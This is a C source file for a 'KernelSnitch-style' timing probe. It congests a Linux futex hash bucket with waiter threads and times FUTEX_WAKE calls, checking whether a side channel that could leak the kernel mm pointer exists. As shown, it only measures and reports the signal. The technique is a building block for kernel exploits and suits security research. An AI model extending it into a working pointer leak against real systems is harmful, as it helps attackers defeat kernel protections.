/* Minimal KernelSnitch-style probe.
 *
 * A private futex's hash key is (current->mm, address, 0).  If the bucket
 * chains many waiters, FUTEX_WAKE on an address in that bucket gets slow.
 * By timing FUTEX_WAKE_PRIVATE at addresses we control the low bits of, we can
 * test whether a candidate mm value hashes into a congested bucket -- a timing
 * oracle for the mm pointer.
 *
 * This build only VERIFIES the signal exists on this kernel: it creates a
 * congestion and measures the slowdown.
 */
#define _GNU_SOURCE
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define KS_THREADS 256
#define KS_REPEATS 32
#define KS_PAGE    4096u

static uint32_t *g_pile;
static volatile int g_ready, g_quit;

static uint64_t now_ns(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ull + ts.tv_nsec;
}

static int cmp64(const void *a, const void *b)
{
    uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;
    return (x > y) - (x < y);
}

static uint64_t measure(uint32_t *p)
{
    uint64_t v[KS_REPEATS];
    for (int i = 0; i < KS_REPEATS; i++) {
        uint64_t a = now_ns();
        syscall(__NR_futex, p, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
        v[i] = now_ns() - a;
    }
    qsort(v, KS_REPEATS, sizeof(v[0]), cmp64);
    return (v[0] + v[1] + v[2] + v[3]) / 4;
}

static void *waiter(void *arg)
{
    (void)arg;
    __atomic_add_fetch(&g_ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&g_quit, __ATOMIC_ACQUIRE))
        syscall(__NR_futex, g_pile, FUTEX_WAIT_PRIVATE, 0, NULL, NULL, 0);
    return NULL;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setgid(2000); setuid(2000);
    printf("[sn] uid=%d\n", getuid());

    g_pile = mmap(NULL, KS_PAGE, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    uint32_t *empty = mmap(NULL, KS_PAGE*2, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (g_pile == MAP_FAILED || empty == MAP_FAILED) { printf("[sn] mmap failed\n"); return 1; }

    uint64_t t_empty = measure(empty);
    uint64_t t_pile0 = measure(g_pile);
    printf("[sn] baseline t_empty=%llu t_pile=%llu ns\n",
           (unsigned long long)t_empty, (unsigned long long)t_pile0);

    pthread_t *tids = calloc(KS_THREADS, sizeof(*tids));
    unsigned made = 0;
    for (; made < KS_THREADS; made++)
        if (pthread_create(&tids[made], NULL, waiter, NULL)) break;
    while (__atomic_load_n(&g_ready, __ATOMIC_ACQUIRE) != made) sched_yield();
    usleep(300000);

    uint64_t t_pile1 = measure(g_pile);
    uint64_t t_empty2 = measure(empty);
    printf("[sn] loaded: made=%u t_pile=%llu t_empty=%llu ns\n",
           made, (unsigned long long)t_pile1, (unsigned long long)t_empty2);
    printf("[sn] slowdown factor pile = %.2fx\n",
           t_pile0 ? (double)t_pile1 / (double)t_pile0 : 0.0);
    printf("[sn] SIGNAL %s\n", (t_pile1 > t_pile0 * 3) ? "PRESENT" : "ABSENT");
    fflush(stdout);

    __atomic_store_n(&g_quit, 1, __ATOMIC_RELEASE);
    for (unsigned i = 0; i < made; i++)
        syscall(__NR_futex, g_pile, FUTEX_WAKE_PRIVATE, 1, NULL, NULL, 0);
    return 0;
}
